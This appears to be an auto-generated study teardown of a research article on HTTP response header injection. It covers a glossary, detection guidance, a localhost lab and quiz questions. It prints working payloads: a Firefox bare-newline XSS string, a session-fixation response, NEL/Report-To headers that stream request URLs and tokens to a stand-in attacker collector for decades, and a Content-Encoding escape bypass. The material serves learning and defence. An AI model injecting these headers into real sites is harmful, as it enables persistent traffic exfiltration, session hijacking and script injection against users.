> **Automated Critic Score:** `10/10` (Verified Single-Source + Tavily Open-Web)

# Teardown: What damage can you do with response header injection?

* **Primary Source Anchor:** What damage can you do with response header injection? — Gareth Heyes (Thursday, 17 December 2026) — [Primary Report](https://portswigger.net/research/response-header-injection)
* **Zero-Assumptions Context:** Web applications routinely take user-supplied input and echo or append it into outgoing HTTP response headers (such as redirection paths, custom error messages, or metadata headers). Standard web architecture assumes that CRLF (`\r\n`) characters or header delimiters are strictly scrubbed, or that HTTP/1.1 wire framing and downstream browser parsers will reject or safely encode malformed response boundaries. Organizations run these applications to manage dynamic user flows, route caching layers, and implement security policies. Before exploitation, response headers are strictly controlled by server-side business logic, ensuring that clients receive well-formed framing and validated metadata.

* **Foundational Glossary (Strictly From This Article):**
  * **Response Header Injection:** An injection vulnerability where untrusted user input is unsafely concatenated into HTTP response headers, allowing attackers to introduce new headers, split response streams, or manipulate downstream browser parsing.
  * **No-Vary-Search:** A caching header (`No-Vary-Search: params`) that tells browser caches (specifically in Chrome) which query parameters to ignore when matching later requests, enabling poisoned cache persistence across disparate URLs.
  * **Network Error Logging (NEL):** A persistent reporting framework configured via response headers that directs the browser to asynchronously POST network request metadata, errors, and success records to an external endpoint for years.
  * **Trusted Types:** A web security API feature that, when run in report-only mode via CSP (`require-trusted-types-for 'script'`), intercepts and reports every string passed to DOM injection sinks, leaking runtime application data.
  * **Content-Encoding:** An HTTP header (`Content-Encoding: gzip` / `br` / `deflate`) that instructs the browser to decompress response bodies before parsing, allowing compressed payloads to bypass server-side escaping mechanisms like `htmlspecialchars`.

---

## 1. How the Researcher Found It (The Messy Middle)
* **Seed clue:** Prompted by colleagues' research into CRLF-powered HTTP desync attacks, the author investigated a narrower question: if an attacker has control over a single response header, what can the browser do for them?
* **Dead ends & gotchas:** Many header injections are initially blocked because applications or WAFs filter out carriage return (`\r`) characters, or because HTTP/2 and HTTP/3 strictly reject raw newlines in header values. Furthermore, standard browser caches normally key responses by exact URLs, limiting the persistence of reflected payloads.
* **Breakthrough pivot:** Discovering browser source code behaviors—such as Firefox splitting lines on bare `\n` without needing `\r`, Chrome's `No-Vary-Search` bypassing URL query parameters, and decompression streams executing *before* HTML escaping filters—transformed low-impact header injections into multi-year logging engines and persistent cache poisoners.

---

## 2. Line-by-Line Wire-Level Dissection (Strictly From This Report)

### A. Firefox Bare-Newline Header Injection
```http
%0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>
```
* **Under the hood:** Firefox splits header lines on a bare newline (`\n`) (`netwerk/protocol/http/nsHttpTransaction.cpp`), quietly skipping malformed lines and ending headers at an empty line. This bypasses filters that only check for traditional CRLF (`\r\n`) sequences. Note that this is restricted to HTTP/1.1 streams.
* **Trust boundary broken:** Assumes that header boundaries require standard CRLF framing, allowing raw newline bytes to inject arbitrary new headers (`Content-Type: text/html`) followed by an empty line and an attacker-controlled HTML body.

### B. Session Fixation via Clear-Site-Data
```http
HTTP/1.1 302 Found
Location: /home
Clear-Site-Data: "cookies", "storage"
Set-Cookie: session=ATTACKER_PRELOGIN_ID; Path=/; Secure; HttpOnly; SameSite=Lax
```
* **Under the hood:** The `Clear-Site-Data` header forces Safari's network process to wipe existing cookies and client-side storage (`WebCore/platform/network/HTTPParsers.cpp`), completely clearing persistent tokens that would otherwise survive traditional cookie overwrites due to path or domain specificity.
* **Trust boundary broken:** Assumes client-side session state and storage are isolated and durable across application redirects, failing to account for forced environmental resets combined with injected pre-login session tokens.

### C. Network Error Logging (NEL) Persistent Request Logger
```http
Report-To: {"group":"collect","max_age":2147483647,"endpoints":[{"url":"https://collector.attacker.example/nel"}]}
NEL: {"report_to":"collect","max_age":2147483647,"include_subdomains":false,"success_fraction":1.0,"failure_fraction":1.0}
```
* **Under the hood:** The `max_age` value (`2147483647`) represents the maximum signed 32-bit integer accepted by Chrome (~68 years), stored persistently in browser policy. Setting `success_fraction: 1.0` forces the browser to asynchronously POST a JSON payload containing full request URLs (including query strings and sensitive access tokens), methods, and statuses to the collector for *every* successful request on that origin.
* **Trust boundary broken:** Assumes response headers only apply to the immediate HTTP response transaction, ignoring persistent client-side policy stores that outlive the session and silently exfiltrate future application traffic.

### D. Bypassing HTML Escaping via Content-Encoding (Deflate/Brotli)
```http
Content-Encoding: deflate
```
* **Under the hood:** The server reflects user input inside a JSON structure (e.g., `{"data":"<?=htmlspecialchars($_GET['x'])?>"}`), running `htmlspecialchars` which encodes `<`, `>`, `"`, `'`, and `&`. However, injecting `Content-Encoding: deflate` forces the browser to decompress the body *after* the server encodes it. Because Chrome's raw deflate decoder treats the server's leading prefix (`{"data":"`) as compressed data, an attacker can craft a payload whose compressed bit-stream survives strict ASCII HTML escaping, evaluating into executable JavaScript tags (e.g., `<img src onerror=alert(1)>`) upon browser decompression.
* **Trust boundary broken:** Assumes that applying output encoding (`htmlspecialchars`) at the application layer guarantees safe rendering, failing to recognize that downstream protocol decompression engines process raw byte streams post-transport.

---

## 3. Cross-Platform Detection & Hunting Bridge

* **AWS / Cloud / SaaS Telemetry:**
  * **ALB / CloudFront / API Gateway Access Logs:** Hunt for request paths, query parameters, or upstream target responses containing raw newline characters (`%0a`, `%0d`, `\r`, `\n`) or suspicious response headers (`Clear-Site-Data`, `No-Vary-Search`, `Reporting-Endpoints`, `NEL`).
  * **WAF Logs (AWS WAF / Cloudflare):** Inspect rule evaluations tracking anomalies in HTTP response headers, specifically looking for injection attempts targeting content-type mutation (`text/html`), unexpected encoding overrides (`Content-Encoding: br` / `deflate`), or repeated requests triggering reporting policy configurations.
  * **SaaS Audit Logs:** Monitor for unexpected bulk cookie invalidations, sudden spikes in origin redirection patterns, or anomalous egress traffic hitting external collector endpoints matching `Report-To` or `NEL` JSON payloads.

* **macOS / Local Endpoint Mapping:**
  * **Local Reverse Proxies / Localhost Testing (Charles, Burp, mitmproxy):** Hunt for local loopback development traffic where HTTP/1.1 response streams contain injected headers or raw newline delimiters manipulating local browser parsing behaviors.
  * **Browser Profile State (Chrome/Safari Network Policies):** Inspect local browser policy stores, network error logging databases, and cached site metadata on macOS disk paths (`~/Library/Application Support/Google/Chrome/...`) for abnormal persistent `NEL` or `Report-To` policies registered to arbitrary origins.

---

## 4. Safe Personal-Mac Lab (5-10 Min)

* **Run locally:**
```bash
python3 -c '
import http.server, socketserver

class HeaderInjectionHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        # Simulating response header injection via bare newline
        self.send_header("Location", "/home\nContent-Type: text/html\n\n<script>console.log(\"HEADER_INJECTION_TEST_SUCCESS\")</script>")
        self.end_headers()

with socketserver.TCPServer(("127.0.0.1", 8080), HeaderInjectionHandler) as httpd:
    print("Serving test server on http://127.0.0.1:8080...")
    httpd.handle_request()
'
```

* **What to look for:** Observe how the Python test server crafts the response using raw newlines (`\n`), simulating how a vulnerable application propagates injected headers and body content when parsed by HTTP/1.1 clients.
* **1-line cleanup:** 
```bash
pkill -f "http.server" || true
```

---

## 5. Blind Recall Check

* **60-Second Look Back:** First teardown — no prior recall yet.
* **Today's 2 Questions:**
  1. Why does Firefox successfully parse an injected header payload containing bare newlines (`\n`) without carriage returns (`\r`), while HTTP/2 and HTTP/3 reject it?
     <details><summary>Reveal Answer</summary>Firefox explicitly splits header lines on a bare newline (`\n`) in its transaction code (<code>nsHttpTransaction.cpp</code>) and skips malformed lines, whereas HTTP/2 and HTTP/3 binary framing strictly prohibit raw newlines in header values.</details>
  2. How does combining `Content-Encoding: deflate` with application-layer `htmlspecialchars` allow an attacker to achieve XSS through correctly escaped JSON?
     <details><summary>Reveal Answer</summary>The server applies <code>htmlspecialchars</code> to the compressed byte-stream or prefix reflection. Because Chrome's deflate decoder processes raw bytes and decompresses the stream *after* transport, properly aligned compressed bit-streams bypass HTML entity encoding and decode directly into raw HTML/JavaScript tokens (such as tags and event handlers).</details>

---

## 6. Supplemental External Explainers (Tavily Open-Web)
* [Header Injection Prevention Guide | SecureCodingHub](https://www.securecodinghub.com/guides/header-injection): Reviews foundational mitigation strategies and architectural flaws associated with inserting user input directly into HTTP response headers.
* [HTTP Header Injection | Waratek User Documentation](https://docs.waratek.com/portal-dedicated/user-guide/rules-wizard/http-header-injection): Outlines the mechanics of CRLF injection, header separation, and how unexpected delimiters break out of message headers into the HTTP response body.
